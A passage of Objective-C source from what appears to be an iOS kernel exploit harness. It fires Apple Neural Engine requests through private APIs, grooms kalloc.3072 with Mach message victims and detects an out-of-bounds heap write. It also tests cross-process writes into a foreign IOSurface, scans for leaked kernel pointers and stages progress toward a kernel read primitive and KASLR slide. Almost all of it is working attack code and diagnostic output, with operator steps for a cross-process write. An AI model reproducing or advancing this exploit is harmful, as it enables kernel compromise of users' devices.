                    g_foreignOutSid, g_foreignUsePre];
                p044_slot_audit(out, "armed");
            }
        }
    }

    if (g_aneModelOk && g_aneReqOk) {
        fireMode = @"client-evaluate";
        fireRc = p044_ane_client_fire(out);
        if (fireRc == 1) {
            [out appendString:@"  client fire: evaluate ok\n"];
        } else if (fireRc == 0) {
            [out appendString:@"  [!] evaluate returned NO — kernel rejected; NOT re-firing with CoreML this boot (one fire per tap)\n"];
        } else {
            [out appendString:@"  [!] evaluate not attempted\n"];
        }
    } else {
        [out appendString:@"  _ANEClient lane unavailable — falling back to CoreML 191 predict (ids[] neutered)\n"];
        fireMode = @"coreml-fallback";
    }

    /* v75.2: INLINE DirectPath DeviceOpen immediately after the evaluate.
       This is the only moment the ANE is actually powered (the direct
       evaluate engaged it); p151's CPU-model wake could not power it. */
    [out appendString:@"\n=== PHASE 5d: INLINE DirectPath DeviceOpen (post-evaluate) ===\n"];
    [out appendString:[P151ANEDeviceOpen probeInline]];
    p044_write_log(out);
    if ([fireMode isEqual:@"coreml-fallback"]) {
    if (!model) {
        [out appendString:@"  model A absent (MIL lane) — CoreML fallback predict skipped; "
                          "the ANE fire evidence is the oracle this boot\n"];
    } else {
    NSError *err = nil;
    id<MLFeatureProvider> prediction = [model predictionFromFeatures:provider error:&err];
        predOK = (prediction != nil);
    if (prediction) {
            [out appendFormat:@"  inference ok — prediction returned (%@)\n",
                p044_model_is_addchain()
                    ? @"UNEXPECTED with addchain — check model"
                    : @"non-addchain: OK only if the OUTPUT record did NOT steer to the foreign sid"];
    } else {
            [out appendFormat:@"  prediction FAILED: %@ (code=%ld) — %@\n",
                err ? err.localizedDescription : @"<nil>", err ? (long)err.code : 0L,
                p044_model_is_addchain()
                    ? @"EXPECTED with addchain"
                    : @"non-addchain: expected when the OUTPUT record steered to the foreign sid (the result went to THEIR memory — oracle is the 6f diff)"];
        }
    }
    }
    [out appendFormat:@"  fire=%@ rc=%d pred=%s\n", fireMode, fireRc, predOK ? "OK" : "FAILED"];
    p044_slot_audit(out, "post-fire");
    p044_write_log(out);

    long bW = dispatch_semaphore_wait(bDone, dispatch_time(DISPATCH_TIME_NOW, 15 * NSEC_PER_SEC));
    [out appendString:@"\n=== PHASE 5b: Direct B concurrent result (consume-forge signal) ===\n"];
    [out appendString:bBuf];
    g_yBc = yBcLocal;
    if (bW != 0) {
        [out appendString:@"  [!] Direct B STILL IN FLIGHT 15s — B wedged mid-prewire (possible forge; check panic pack if the boot dies)\n"];
    } else if (g_aneBOk && g_aneBReqOk) {
        [out appendFormat:@"  [v71] Direct B rc=%d t=%.3fs (t~0 = cache/serialize; t>0.01 = CheckandPrewire ran)\n",
            g_aneBFireRc, isnan(g_aneBFireT) ? 0.0 : g_aneBFireT];
        if (g_aneBFireRc == 0) {
            [out appendString:@"  *** Direct B evaluate FAILED — geometry/count/sid mismatch mid-prewire is a consume-forge candidate (bar half two) ***\n"];
        } else if (!isnan(g_aneBFireT) && g_aneBFireT < 0.005) {
            [out appendString:@"  [*] Direct B t<5ms — likely serialized/cached on sharedConnection; overlap with A's fill may have been zero this tap\n"];
        } else {
            [out appendString:@"  [v71] Direct B completed with t>5ms — MemoryMap ran. Adjacency of A's OOB into B.record[0] is the remaining variable.\n"];
        }
        if (g_aneBOutSid && p044_sfLookup && p044_sfUseCount) {
            CFTypeRef bo = p044_sfLookup(g_aneBOutSid);
            if (bo) {
                uint32_t uc = p044_sfUseCount(bo);
                [out appendFormat:@"  [v71] Direct B outSid=%u useCount=%u (bump = MemoryMap wired B's output)\n",
                    g_aneBOutSid, uc];
                P044_RELEASE(bo);
            }
        }
    } else {
        [out appendString:@"  [v71] Direct B was not armed\n"];
    }
    p044_write_log(out);

    [out appendString:@"\n=== PHASE 5c: NEON scan t+0 ===\n"];
    int neonPost = [self neon_scan:out tag:@"t+0"];
    p044_write_log(out);

    // 7. Immediate victim scan (t+0)
    [out appendString:@"\n=== PHASE 6: Immediate victim scan (t+0) ===\n"];
    int hits = [self scanVictims:pairs out:out];
    [out appendFormat:@"  t+0 victim hits=%d\n", hits];
    if (!predOK) {
        if (hits > 0) {
            [out appendFormat:@"  NOTE: no predict return but OOB signals present (hits=%d) — fire may be a corruption effect.\n", hits];
        } else if ([fireMode isEqual:@"coreml-fallback"]) {
            [out appendString:@"  NOTE: predict FAILED and no t+0 signals yet — see watcher window.\n"];
        }
    }
    p044_write_log(out);

    [out appendString:@"\n=== PHASE 6d: CoreML B post-fire SKIPPED (v71 Direct B already evaluated once) ===\n"];
    [out appendString:@"  [v71] a second B evaluate would be cached. Consume-forge evidence is PHASE 5b + extra out_entry scan.\n"];
    p044_write_log(out);

    // 6e. Reclaim read-back (v48 F4: freed-hole lane — panic-B shape)
    [out appendString:@"\n=== PHASE 6e: reclaim read-back (fresh 0xc00 surfaces may reuse the spilled hole) ===\n"];
    int reclaimHits = [self reclaimReadbackOut:out];
    [out appendFormat:@"  reclaim read-back: forged=%d hits=%d\n", g_cls_readback, reclaimHits];
    p044_write_log(out);

    // 6f (v52) FOREIGN OUTPUT READ-BACK — the OUTPUT-SID LANE oracle.
    //   The foreign target was snapshotted pre-fire. If the ANE inference ran
    //   anywhere in the request path, its result (or its scratch write) now
    //   lives in the foreign surface: cross-process WRITE. Use count bump =
    //   mapping happened even if inference was rejected downstream.
    [out appendString:@"\n=== PHASE 6f: foreign output read-back (OUTPUT-SID LANE oracle) ===\n"];
    if (g_foreignOutSid == 0) {
        [out appendString:@"  [ ] no foreign target this boot (census empty or lookup fallback) — lane idle\n"];
        } else {
        CFTypeRef f = p044_sfLookup(g_foreignOutSid);
        if (!f) {
            [out appendFormat:@"  [!] foreign sid %u no longer resolves post-fire\n", g_foreignOutSid];
        } else {
            if (p044_sfUseCount) g_foreignUsePost = p044_sfUseCount(f);
            g_foreignLockRc = p044_sfLock(f, 1, NULL); /* read-only */
            if (g_foreignLockRc == 0) {
                uint8_t *b = (uint8_t *)p044_sfBase(f);
                if (b) {
                    /* v59: FULL 0x4000 diff (snap was 64B before — we were blind
                       to everything past byte 64; now0=586a0000 constant across
                       runs with different input sums says bytes 0..7 are a
                       header/status word, NOT the addchain output). */
                    g_foreignDiff = 0;
                    for (size_t i = 0; i < sizeof(g_foreignSnap); i++)
                        if (b[i] != g_foreignSnap[i]) g_foreignDiff++;
                    [out appendFormat:@"  foreign sid=%u useCount %u->%u lockRO=ok diff=%d/16384 "
                                      @"now0=%02x%02x%02x%02x %02x%02x%02x%02x\n",
                        g_foreignOutSid, g_foreignUsePre, g_foreignUsePost, g_foreignDiff,
                        b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]];

                    /* v59: changed-word map — u32 granularity, old→new, cap 64 words.
                       This locates the real payload region(s) inside the surface. */
                    if (g_foreignDiff > 0) {
                        int words = 0;
                        [out appendString:@"  [v59] changed words (off u32 old->new):\n"];
                        for (size_t off = 0; off + 4 <= sizeof(g_foreignSnap) && words < 64; off += 4) {
                            uint32_t o = *(uint32_t *)&g_foreignSnap[off];
                            uint32_t n = *(uint32_t *)&b[off];
                            if (o != n) {
                                [out appendFormat:@"    0x%04zx: %08x -> %08x\n", off, o, n];
                                words++;
                            }
                        }
                        if (words == 64)
                            [out appendString:@"    ... (capped at 64 words — see sidecar dump)\n"];
                    }

                    /* v59: expected-sum scan — if the ANE wrote the addchain
                       output, the CoreML-lane expected sum (u32 LE) appears
                       somewhere in the surface. Also scan fp16. */
                    if (!isnan(g_expectedSum)) {
                        uint32_t want = (uint32_t)g_expectedSum;
                        int found = 0;
                        for (size_t off = 0; off + 4 <= sizeof(g_foreignSnap); off += 4) {
                            if (*(uint32_t *)&b[off] == want) {
                                [out appendFormat:@"  [v59] EXPECTED SUM %.0f (0x%08x u32 LE) FOUND at off 0x%04zx\n",
                                    g_expectedSum, want, off];
                                found++;
                                if (found >= 4) break;
                            }
                        }
                        if (!found)
                            [out appendFormat:@"  [v59] expected sum %.0f (0x%08x) not present as u32 LE — "
                                              @"payload is not the raw integer sum (see sidecar)\n",
                                g_expectedSum, want];
                    }

                    /* v60 passthrough content oracle: scan for OUR staged
                       input fill pattern (0xNN×4 u32, N in 0x41..0x50 — the
                       per-surface fill bytes). If the passthrough output
                       carried input content into the foreign surface, these
                       words appear = OUR bytes in THEIR memory. */
                    {
                        int pat = 0;
                        for (size_t off = 0; off + 4 <= sizeof(g_foreignSnap); off += 4) {
                            uint32_t w = *(uint32_t *)&b[off];
                            uint8_t n0 = (uint8_t)(w & 0xff);
                            if (n0 >= 0x41 && n0 <= 0x50 &&
                                w == ((uint32_t)n0 * 0x01010101u)) {
                                if (pat == 0)
                                    [out appendFormat:@"  [v60] INPUT PATTERN 0x%02x%02x%02x%02x FIRST at off 0x%04zx "
                                                    @"(our staged input fill in the FOREIGN surface)\n",
                                        n0, n0, n0, n0, off];
                                pat++;
                            }
                        }
                        if (pat > 0)
                            [out appendFormat:@"  [v60] INPUT PATTERN WORDS=%d — passthrough carried OUR content "
                                            @"into the FOREIGN surface (see sidecar)\n", pat];
                    }

                    /* v59: sidecar binary dump — full 0x4000 post-fire surface.
                       BUG FIX: /var/mobile/Documents is NOT app-sandbox-writable (open
                       failed 20:01 run). Use the SAME app-container Documents dir the
                       p044 log writes to. Pull via SSH from the app container:
                       .../Data/Application/&lt;UUID&gt;/Documents/p044_outdump.bin */
                    {
                        NSString *docs = NSSearchPathForDirectoriesInDomains(
                            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
                        NSString *dumpPath = [docs stringByAppendingPathComponent:@"p044_outdump.bin"];
                        int dfd = open(dumpPath.fileSystemRepresentation,
                                       O_CREAT | O_WRONLY | O_TRUNC, 0644);
                        if (dfd >= 0) {
                            ssize_t wr = write(dfd, b, sizeof(g_foreignSnap));
                            fcntl(dfd, F_FULLFSYNC);
                            close(dfd);
                            [out appendFormat:@"  [v59] sidecar dump written %zd/16384 B -> %@\n",
                                wr, dumpPath];
                        } else {
                            [out appendFormat:@"  [v59] sidecar dump open FAILED errno=%d path=%@\n",
                                errno, dumpPath];
                        }
                    }

                    if (g_foreignDiff > 0) {
                        [out appendFormat:
                            @"  *** ANE WRITE SIGNAL: output surface content CHANGED (%d/16384 bytes) "
                            @"across the fire — the consumer mapped sid %u and something in the "
                            @"request path WROTE it. Changed-word map + sidecar decide header vs "
                            @"real addchain payload. ***\n", g_foreignDiff];
                    } else {
                        [out appendString:@"  [ ] content unchanged (full 0x4000) — if useCount "
                                          @"bumped, the MAPPING happened but inference was rejected "
                                          @"before any write (expected: status 0x2 kills inference)\n"];
                    }
                }
                p044_sfUnlock(f, 1, NULL);
            } else {
                [out appendFormat:@"  [!] post-fire foreign lock rc=%d (content check skipped; "
                                  @"useCount %u->%u still reported)\n",
                    g_foreignLockRc, g_foreignUsePre, g_foreignUsePost];
            }
            P044_RELEASE(f);
        }
    }
    p044_write_log(out);

    // 8. Stop churn, start late watcher over the queued drains
    g_churn_go = 0;
    pthread_join(churnTid, NULL);
    [out appendString:@"  churn stopped\n"];
    p044_write_log(out);

    g_watchDrain = drain;
    g_watchScanned = calloc(DRAIN_COUNT, 1);
    pthread_t watchTid;
    BOOL watcherStarted = NO;
    if (g_watchScanned) {
        g_watch_go = 1;
        if (pthread_create(&watchTid, NULL, watch_worker, NULL) == 0) {
            watcherStarted = YES;
        } else {
            g_watch_go = 0;
        }
    }

    if (watcherStarted) {
        [out appendFormat:@"\n=== PHASE 6b: late watcher running for %.0fs (delayed landings) ===\n",
            WATCH_SECONDS];
        p044_write_log(out);
        int ticks = (int)(WATCH_SECONDS / 5.0);
        for (int t = 0; t < ticks; t++) {
            [NSThread sleepForTimeInterval:5.0];
            neonPost += [self neon_scan:out tag:[NSString stringWithFormat:@"watch+%ds", (t + 1) * 5]];
            p044_write_log(out);
        }
        g_watch_go = 0;
        pthread_join(watchTid, NULL);
        pthread_mutex_lock(&g_evLock);
        int evc = g_evTotal;
        int evStored = g_evCount;
        pthread_mutex_unlock(&g_evLock);
        [out appendFormat:@"  watcher events=%d (stored=%d)\n", evc, evStored];
        p044_write_log(out);
    }

    [out appendString:@"\n=== PHASE 6c: NEON scan end ===\n"];
    neonPost += [self neon_scan:out tag:@"end"];
    p044_write_log(out);

    // 9. Detailed event dump
    [out appendString:@"\n=== EVENTS ===\n"];
    pthread_mutex_lock(&g_evLock);
    [out appendFormat:@"  captured=%d stored=%d (cap %d)\n", g_evTotal, g_evCount, EVENT_LOG_MAX];
    for (int e = 0; e < g_evCount; e++) {
        ev_t *ev = &g_events[e];
        switch (ev->kind) {
            case 1:
                [out appendFormat:@"  *** PORT-KIND SIGNAL victim=%u recv kr=0x%x corrupt_msgh_size=0x%x ***\n",
                    ev->idx, ev->kr, ev->corruptSize];
                break;
            case 2:
                [out appendFormat:@"  DRAIN-HIT drain=%u (LATE LANDING, inline corrupted)\n", ev->idx];
                hexdump16(ev->body, 0, out);
                kptr_scan(ev->body, ev->idx, out);
                break;
            case 3:
                [out appendFormat:
                    @"  *** PORT-KIND SIGNAL drain=%u recv kr=0x%x corrupt_msgh_size=0x%x — KERNEL REJECTED CORRUPTED DESCRIPTORS ***\n",
                    ev->idx, ev->kr, ev->corruptSize];
                break;
            case 4:
                [out appendFormat:
                    @"  *** INLINE-REJECTION victim=%u recv kr=0x%x corrupt_msgh_size=0x%x ***\n",
                    ev->idx, ev->kr, ev->corruptSize];
                break;
            case 5:
                [out appendFormat:@"  *** PORT-KIND HIT victim=%u (payload diff, see HIT line) ***\n", ev->idx];
                break;
            case 6:
                [out appendFormat:@"  *** DESC-TILE FORGE victim=%u recv kr=0x%x (8-desc probe rejected; record bytes on desc3..8) ***\n",
                    ev->idx, ev->kr];
                break;
            default:
                break;
        }
    }
    pthread_mutex_unlock(&g_evLock);
    p044_write_log(out);

    // VERDICT
    [out appendString:@"\n=== VERDICT ===\n"];
    [out appendFormat:@"  fire=%@ rc=%d t+0_hits=%d neon_postfire=%d events_total=%d\n",
        fireMode, fireRc, hits, neonPost, g_evTotal];
    [out appendFormat:@"  client: model=%d request=%d readback=%d\n",
        g_aneModelOk, g_aneReqOk, g_cls_readback];
    if (predOK && [fireMode isEqual:@"coreml-fallback"] && p044_model_is_addchain()) {
        [out appendString:@"\n*** MODEL FLAG: addchain model but prediction SUCCEEDED (unexpected) ***\n"];
    }
    if (predOK && g_foreignOutSid != 0) {
        [out appendString:@"\n*** LANE FLAG: prediction SUCCEEDED with the OUTPUT-SID lane armed — the OUTPUT record did NOT steer (the result landed in OUR output; foreign sid untouched) ***\n"];
    }
    if (!predOK && g_foreignDiff > 0) {
        [out appendFormat:@"\n*** EMBERFORGE CANDIDATE: prediction FAILED + foreign surface CHANGED (%d/16384 B) — the request wrote into the FOREIGN output; word map + sidecar decide the content. Milestone only on proven content. ***\n",
            g_foreignDiff];
    }
    BOOL conversion = (g_cls_desc_forged > 0) || (g_cls_body_forged > 0 && g_cls_kptr > 0);
    BOOL occupancy = ((g_cls_fp > 0) || (g_cls_forge_sid > 0) || (g_cls_out_entry > 0)) && !conversion;
    [out appendFormat:@"\n=== CONVERSION BAR ===\n"];
    [out appendFormat:@"  fingerprint=%d kptr=%d kptr_tail>=0x3e0=%d\n",
        g_cls_fp, g_cls_kptr, g_cls_kptr_tail];
    [out appendFormat:@"  body_forged=%d desc_type_forged=%d kernel_reject=%d\n",
        g_cls_body_forged, g_cls_desc_forged, g_cls_reject];
    [out appendFormat:@"  desc_tile_reject=%d (v49 8-desc probe rejects = record bytes forged desc dispositions on a LIVE kmsg; NOT auto-conversion, kernel-visible desc-region forge)\n",
        g_cls_desc_reject];
[out appendFormat:@"  record_forge: forge_seen=%d out_entry=%d yB1=%s%.0f yB2=%s%.0f yBc=%s%.0f %s\n",
        g_cls_forge_sid, g_cls_out_entry,
        isnan(g_yB1) ? "<" : "", isnan(g_yB1) ? 0.0 : g_yB1,
        isnan(g_yB2) ? "<" : "", isnan(g_yB2) ? 0.0 : g_yB2,
        isnan(g_yBc) ? "<" : "", isnan(g_yBc) ? 0.0 : g_yBc,
        g_cls_forge_sid > 0 ? "BAR HALF ONE PASSED (client-chosen sids in spilled records)" : "(no client-chosen sids seen)"];
    if (g_cls_out_entry > 0)
        [out appendString:@"  *** A's OUTPUT entry spilled — full table spans inputs 192..253 + output 254 ***\n"];
    [out appendFormat:@"  foreign-lane: target=%u use %u->%u diff=%d/16384 %s\n",
        g_foreignOutSid, g_foreignUsePre, g_foreignUsePost, g_foreignDiff,
        g_foreignOutSid == 0 ? "(idle)" :
            (g_foreignDiff > 0 ? "*** ANE WRITE SIGNAL (output surface changed; see [v59] word map + p044_outdump.bin) ***" :
            (g_foreignUsePost != g_foreignUsePre ? "(mapped, no write — inference rejected)" : "(no change)"))];
    if (!isnan(g_yBc) && !isnan(g_yB1) && g_yB1 != g_yBc)
        [out appendString:@"  *** CONSUME-FORGE SIGNAL: yBc != yB1 with A's sids clobbering B's mapRequest table (bar half two candidate) ***\n"];
    [out appendFormat:@"  readback: reclaim_forged=%d (fresh 0xc00 IOSurface scan of the spilled hole)\n",
        g_cls_readback];
    [out appendFormat:@"  occupancy=%s  conversion=%s  hasKread=NO\n",
        occupancy ? "YES" : "NO", conversion ? "YES" : "NO"];
    if (conversion) {
        [out appendString:@"  CONVERSION CANDIDATE — forged descriptors or body+kptr. Still not kread32.\n"];
        [out appendString:@"  Do not recv fat type-3. KREAD button is commitSlide.\n"];
    } else if (occupancy) {
        [out appendString:@"  OCCUPANCY WRITE — pad is ANE {surfaceId,0xcN,1,1}, body stayed 2, desc type PORT.\n"];
        [out appendString:@"  Recv copied our extra back. That is not kread.\n"];
        if (g_cls_forge_sid > 0) {
            [out appendString:@"  *** FORGED-SID RECORDS PRESENT — spilled body carries client-chosen sids (Chain 1 Step 2) ***\n"];
            [out appendString:@"  Half one of the record-forge bar. Conversion still needs desc forge or kptr.\n"];
        }
    } else if (g_cls_forge_sid > 0) {
        [out appendString:@"\n*** FORGED-SID RECORDS WITHOUT OCCUPANCY HIT — see EVENTS dump ***\n"];
    }

    if (occupancy || conversion || hits > 0) {
        [out appendString:@"\n*** OOB WRITE CONFIRMED (occupancy store into kalloc.3072) ***\n"];
        if (hits == 0 && occupancy)
            [out appendString:@"t+0 miss; watcher caught the same extra (delayed recv, still occupancy).\n"];
        [out appendString:@"Fingerprint: [u32 surfaceId][u32 0xcN counter][1][1], 16B stride.\n"];
        [out appendString:@"KPTR lines (if any) = leftover kernel VA in the extra tail. Leak, not hasKread.\n"];
        [out appendString:@"PORT-KIND REJECT = kernel refused the kmsg. Not copyout conversion.\n"];
        [out appendString:@"commitSlide only after kread32(kbase)==MH_MAGIC_64. Use the KREAD button.\n"];
    } else if (g_evTotal > 0) {
        [out appendString:@"\n*** LATE-WINDOW EVENT CONFIRMED (watcher) ***\n"];
        [out appendString:@"Event without ANE fingerprint — see EVENTS. Still not hasKread.\n"];
    } else if (neonPost > 0) {
        [out appendString:@"\n*** NEON-WITNESS post-fire mismatch with no kmsg hits ***\n"];
        [out appendString:@"Thread NEON state moved; kalloc.3072 victims quiet. Not hasKread.\n"];
    } else if (predOK) {
        [out appendString:@"\nPredict succeeded (fallback lane) but no corruption detected.\n"];
    } else {
        [out appendString:@"\nNo corruption in the observation window.\n"];
        [out appendString:@"prediction FAILED and no kmsg/NEON signals — see prediction_status.\n"];
    }

    // Cleanup
    [out appendString:@"\n\n=== CLEANUP ===\n"];
    [self stopWitnesses];
    for (uint32_t i = 0; i < DRAIN_COUNT; i++) {
        if (drain[i]) {
            if (!g_watchScanned || !g_watchScanned[i]) {
                recv_msg(drain[i], NULL, RECV_WAIT_MS_EMPTY);
            }
            mach_port_destroy(mach_task_self(), drain[i]);
        }
    }
    for (uint32_t i = 0; i < PAIR_COUNT; i++) {
        if (pairs[i].victim) {
            if (!pairs[i].done) {
                recv_msg(pairs[i].victim, NULL, RECV_WAIT_MS_EMPTY);
            }
            mach_port_destroy(mach_task_self(), pairs[i].victim);
        }
        if (pairs[i].hole) mach_port_destroy(mach_task_self(), pairs[i].hole);
    }
    free(pairs);
    free(drain);
    if (g_watchScanned) {
        free(g_watchScanned);
        g_watchScanned = NULL;
    }
    g_watchDrain = NULL;
    /* v69: in-flight window. Round 6 closed the post-release hold: the
       guest stayed unsuspended (maxGap 2.1s, rendered 248.9/251.1s) and
       the standalone still could not resolve the held output. Mid-tap
       bands resolve while these surfaces exist. Sleep here, ports already
       destroyed, every request surface still retained. The standalone
       census has to land before this returns. */
    if (g_guestHoldANE && g_p044_outSid && g_nSurf) {
        [out appendFormat:@"  [v69] IN-FLIGHT WINDOW OPEN sid=%u surfaces=%u for 180s — fire the standalone now\n",
            g_p044_outSid, g_nSurf];
        p044_write_log(out);
        for (int sec = 0; sec < 180; sec++) sleep(1);
        [out appendString:@"  [v69] IN-FLIGHT WINDOW CLOSED\n"];
    }
    /* v64: guest ANE-hold — steal the request OUTPUT surface out of the
       release array BEFORE the loop. Stealing the reference (g_surfs slot
       NULLed, no CFRelease) keeps the kernel IOSurface alive with the
       guest task as owner while the user background-suspends the app —
       exactly the round-2 candidate (round-1 plain hold sid 160 did NOT
       resolve cross-process; this one was consumer-MAPPED, so it may sit
       in the shared registry class — note 166). */
    if (g_guestHoldANE && g_p044_outSid && p044_sfGetID) {
        for (uint32_t i = 0; i < g_nSurf; i++) {
            if (g_surfs[i] && p044_sfGetID(g_surfs[i]) == g_p044_outSid) {
                g_guestHold = g_surfs[i]; /* steal — NOT released below */
                g_surfs[i] = NULL;
                g_guestHoldSid = g_p044_outSid;
                g_guestHoldTile = 0; /* not tiled — content = its own inference output */
                break;
            }
        }
    }
    /* 2026-11-28 release-order law: nil the ObjC lane objects BEFORE the
       surface CFRelease loop -- if a wrapper's dealloc releases its surface,
       that release lands while our ref is still held (no double-free; the
       14:19 CFRelease SIGSEGV class). */
    if (!g_guestHold) {
        g_aneReq = nil;
        g_aneBReq = nil;
        g_aneBModel = nil;
        g_aneBClient = nil;
        g_aneClient = nil;
        g_aneModelObj = nil;
        g_aneModelOk = 0;
        g_aneReqOk = 0;
    }
    {
        p044_slot_audit(out, "pre-release");
        uint32_t released = g_nSurf;
        for (uint32_t i = 0; i < released; i++) {
            if (g_surfs[i]) {
                P044_RELEASE(g_surfs[i]);
                g_surfs[i] = NULL;
            }
            g_surfSids[i] = 0;
        }
        g_nSurf = 0;
        [out appendFormat:@"  forge surfaces released (%u)\n", released];
    }
    if (g_guestHold) {
        /* v66: hold active — KEEP the ANE lane objects (request/program
           keeps the OUTPUT surface attached to a live ANE program; the
           11:58 evidence says surfaces resolve cross-task while the
           owner is alive — teardown releases them, released surfaces
           may unbind from the shared registry). Lane objects are
           released at the OBSERVE tap instead. */
        [out appendString:@"  [v76] ANE lane KEPT ALIVE with the hold (request/program still attached; released at the OBSERVE tap)\n"];
    } else {
        g_aneReq = nil;
        g_aneBReq = nil;
        g_aneBModel = nil;
        g_aneBClient = nil;
        g_aneClient = nil;
        g_aneModelObj = nil;
        g_aneModelOk = 0;
        g_aneReqOk = 0;
        g_aneBOk = 0;
        g_aneBReqOk = 0;
        [out appendString:@"  _ANEClient lane released (A+B)\n"];
    }
    if (g_guestHold) {
        [out appendFormat:@"\n=== v69 GUEST ANE HOLD (in-flight window already closed): sid=%u (request OUTPUT surface still held; the standalone census had to land DURING the 180s window above) ===\n",
            g_guestHoldSid];
        if (p044_sfLock(g_guestHold, 1, NULL) == 0) {
            uint8_t *b = (uint8_t *)p044_sfBase(g_guestHold);
            if (b) {
                p044_write_bin(@"p044_guest_pre.bin", b, P044_REQ_OUT_BYTES);
                g_guestPreValid = 1;
                [out appendString:@"  p044_guest_pre.bin written (pre-fire evidence — base bytes above are the guest surface's own pre content).\n"];
            }
            p044_sfUnlock(g_guestHold, 1, NULL);
        } else {
            [out appendString:@"  pre-dump lock FAILED — surface dead at hold time; observe will say so.\n"];
        }
        p044_guest_audio_start(out);
        [out appendString:@"  KEEP THIS APP BACKGROUND-ALIVE (no force-quit) — v68: the AVAudioEngine IO callback keeps it UNSUSPENDED while you switch away. Push this sid as p044_target.txt into the STANDALONE app's Documents (house_arrest) + p044_fill.txt=<pattern e.g. 5eaf,4b1d> + p044_req_in.txt=127 + p044_model.txt=XVRC27_127in_copyout, tap the STANDALONE (its fire aims HERE; decisive line: [v64] FILE-TARGET sid RESOLVES at 3a.5 rt=N), then return and tap with p044_guest.txt again (any content) to OBSERVE: p044_guest_after.bin showing the STANDALONE's chosen pattern at the base = CROSS-PROCESS CHOSEN-CONTENT WRITE into a GUEST-held surface (audio + lane released at observe). Decisive line: [v68] AUDIO TELEMETRY maxGap.\n"];
    }
    [out appendString:@"  cleanup done (witnesses joined)\n"];

    p044_write_log(out);
    return out;
}


/* v78: call this first thing in the app's init(). One read-only lookup per
   id, each released immediately; stores size/format/geometry so a later
   lookup can tell "same surface" from "id handed to a new surface". */
+ (void)birthCensus {
    if (g_birthDone) return;
    g_birthDone = 1;
    if (!p044_sfLookup)
        dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!p044_sfLookup)  p044_sfLookup  = (p044_sf_lookup_t)dlsym(RTLD_DEFAULT, "IOSurfaceLookup");
    if (!p044_sfGetID)   p044_sfGetID   = (p044_sf_getid_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    if (!p044_sfAllocSz) p044_sfAllocSz = (p044_sf_allocsz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetAllocSize");
    if (!p044_sfLookup) return;
    for (uint32_t sid = 1; sid <= P044_SID_MAX; sid++) {
        CFTypeRef f = p044_sfLookup(sid);
        if (!f) continue;
        if (!p044_sfGetID || p044_sfGetID(f) == sid) p044_sid_desc_of(f, &g_birth[sid]);
        P044_RELEASE(f);
    }
}
@end
